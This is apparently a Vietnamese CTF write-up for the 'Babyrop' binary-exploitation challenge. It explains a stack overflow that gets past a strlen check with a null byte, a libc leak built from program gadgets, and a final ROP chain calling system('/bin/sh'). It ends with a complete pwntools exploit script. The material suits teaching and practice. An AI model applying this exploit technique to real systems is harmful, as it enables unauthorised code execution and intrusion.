# Babyrop
## Source code
```c
int __fastcall main(int argc, const char **argv, const char **envp)
{
  char s[64]; // [rsp+0h] [rbp-40h] BYREF

  setup(argc, argv, envp);
  puts("Welcome to KCSC Recruitment !!!");
  printf("Data: ");
  fgets(s, 4919, stdin);
  if ( strlen(s) > 0x40 )
  {
    puts("Buffer overflow ??? No way.");
    exit(0);
  }
  puts("Thank for playing :)");
  return 0;
}
```
## Bug
Code của bài này cực kì ngắn gọn và dễ hiểu.Chỉ cần đọc sơ qua là ta có thể thấy bug cũng như cách bypass cơ chế kiểm tra để thực thi bug 
- Ta có mảng `s` chỉ được khai báo 64 byte tuy nhiên fgets lại cho phép chúng ta nhập vào `s` 4919 byte nghĩa là vượt qua rất rất nhiều.Tuy nhiên bài lại cho một điều kiện if để check xem độ dài của `s` có lớn hơn 64 không nếu lớn hơn thì sẽ exit ngay lập tức

<img width="623" height="164" alt="image" src="https://github.com/user-attachments/assets/bf9505a9-285e-46f0-80ab-d09c5df40673" />

- Nhưng nếu ta biết được cơ chế hoạt động của hàm `strlen` là nó sẽ đọc cho đến khi nào gặp byte null thì sẽ ngừng lại và trả về số lượng byte đã đọc được (không bao gồm byte null).
## How to solve
- Ta chỉ cần nhập byte null vào để cắt quá trình đọc của `strlen` cho thỏa mãn điều kiện để chương trình tiếp tục là được còn phía sau ta nhập cái gì cũng được
- Vì ta có thể đè saved rip nên ý tưởng đầu tiên nảy ra vẫn là ropchain.Tuy nhiên gadget chỉ đầy đủ nhất khi là lấy trong libc thôi vì bài này là dynamic linking mà dynamic linking thì code hàm không nằm ở text mà sẽ nằm ở libc.Nên những gadget ta tìm cũng chỉ là code của bài thôi và chắc chắn nó sẽ không đủ để làm thành ropchain rồi

<img width="1258" height="142" alt="image" src="https://github.com/user-attachments/assets/cdaa34e2-9801-4f47-9068-e9ece87fd075" />

<img width="1255" height="1453" alt="image" src="https://github.com/user-attachments/assets/fadc84af-c6c8-4a01-9bcb-91140c1aa3c8" />

- Buộc để viết được ropchain thì ta phải leak libc.Mà leak thì phải in ra mà in ra tham số phải nằm trong rdi.Và gadget duy nhất mà mình thấy có công dụng nằm trong text đó chính là gadget `pop rax` này

<img width="1143" height="46" alt="image" src="https://github.com/user-attachments/assets/b999af7c-428a-4537-8d32-a24ac46be1a2" />

- Tuy nhiên gadget này lại khá là bẩn khi ngoài `pop rax` ra nó còn làm 2 lệnh khác là `add dil,dil` và ` loopne 0x4011b5 `.Giờ phải phân tích trước xem 2 lệnh này làm gì đã
  - Đầu tiên là add dil,dil thì lệnh khá đơn giản chỉ là cộng byte cuối của thanh ghi rdi với chính nó thôi
    - Trước khi thực thi:
      
      <img width="1275" height="1183" alt="image" src="https://github.com/user-attachments/assets/b95269a0-1b00-4e11-b5a6-cd394ce162c0" />
      
    - Sau khi thực thi:
   
      <img width="1278" height="1163" alt="image" src="https://github.com/user-attachments/assets/4fb8878b-84da-47d9-bcc5-217e080a3e2e" />

  - Tiếp theo là loopne 0x4011b5 thì đây là một lệnh tạo ra vòng lặp trừ rcx đi 1 và check nếu rcx khác 0 và cờ zf bằng 0 thì sẽ nhảy tới 0x4011b5
  <img width="1268" height="630" alt="image" src="https://github.com/user-attachments/assets/089c275d-2996-47f1-ab32-063c415fd814" />

  - Vì đều kiện thỏa mãn nên nó nhảy thẳng vào 0x4011b5 và tại đây có những lệnh sau
  
  <img width="1248" height="266" alt="image" src="https://github.com/user-attachments/assets/27f8ac21-db91-4db8-8c80-a920167a1319" />

  - Trong bài có tác động đến giá trị tại rbp -0x3d nên cũng cần set up rbp sao cho để nó không truy cập vào vùng nhớ không xác định và bị lỗi là xong
- Sau khi thực hiện xong thì ta cũng chỉ control được rax thôi chứ muốn làm gì thì cũng phải đụng đến rdi mà không còn gadget nào ổn để dùng nữa hết.Và vì bài này no pie nên ta có thể lợi dụng các đoạn mã của bài luôn (đây chính là một mẹo)
  
  <img width="1052" height="67" alt="image" src="https://github.com/user-attachments/assets/c250b382-1eac-4a5b-ade6-331df9b15229" />
  
-Nghĩa là ta chỉ cần set up target cần đưa vào rdi và tận dụng gadget pop rax để đưa nó vào rax trước rồi mới tiếp tục dùng gadget có sẵn trong bài để mov rdi,rax thế là đã hoàn thành việc set up rdi và thuận lợi hơn nữa là thay vì phải tự set up printf hay puts để in ra thì đoạn mã của bài nó lại có hàm in luôn nên nó sẽ tự leak cho mình và mình chỉ cần set up target là nơi có chứa libc thôi là được.Và thế là ta đã leak được libc rồi

<img width="438" height="79" alt="image" src="https://github.com/user-attachments/assets/e0bfc67c-48be-4827-af92-b75c17fc4b32" />

- Và một lần nữa vô tình bài nó yêu cầu ta fgets tiếp vào luôn mà vì đã có libc rồi thì việc còn lại chỉ là lấy gadget tạo ropchain và cho nó nhảy vào đó thôi là xong rồi

<img width="1264" height="1329" alt="image" src="https://github.com/user-attachments/assets/586b56ad-392c-4464-9b86-bcf281ffe762" />

## Solution
```c
#!/usr/bin/python3
from pwn import *

context.binary = exe = ELF('./chall_patched', checksec=False)
libc = ELF('./libc.so.6', checksec=False) 
context.terminal = ["cmd.exe", "/c", "start", "wt.exe", "wsl.exe", "bash", "-c"]

def GDB():
    if not args.REMOTE:
        gdb.attach(p, gdbscript = '''

        c
        ''')

s  = lambda data               : p.send(data)
sl = lambda data               : p.sendline(data)
sa = lambda msg, data          : p.sendafter(msg, data)
sla= lambda msg, data          : p.sendlineafter(msg, data)
r  = lambda nbytes=4096        : p.recv(nbytes)
ru = lambda msg, drop=True     : p.recvuntil(msg, drop=drop)
rl = lambda                    : p.recvline()
ia = lambda                    : p.interactive()

if args.REMOTE:
    p = remote('127.0.0.1', 1337)
else:
    p = process(exe.path)
# GDB()
input()
sla(b'Data: ',b'a'*63+b'\0'+p64(0x404e00)+p64(0x0000000000401148)+p64(0x401195)+p64(0x401268))
ru(b'Thank for playing :)')
r(1)
libc_leak=u64(r(6)+b'\0'*2)
print('libc leak:',hex(libc_leak))
libc.address=libc_leak-0x21b780
print('libc base:',hex(libc.address))
poprdi=libc.address+0x000000000002a3e5
binsh=next(libc.search(b'/bin/sh'))
ret=0x00000000004012cc
system=libc.sym['system']
payload=p64(poprdi)+p64(binsh)+p64(ret)+p64(system)
input()
sl(b'a'*63+b'\0'+p64(0x404e00)+payload)
ia()

```

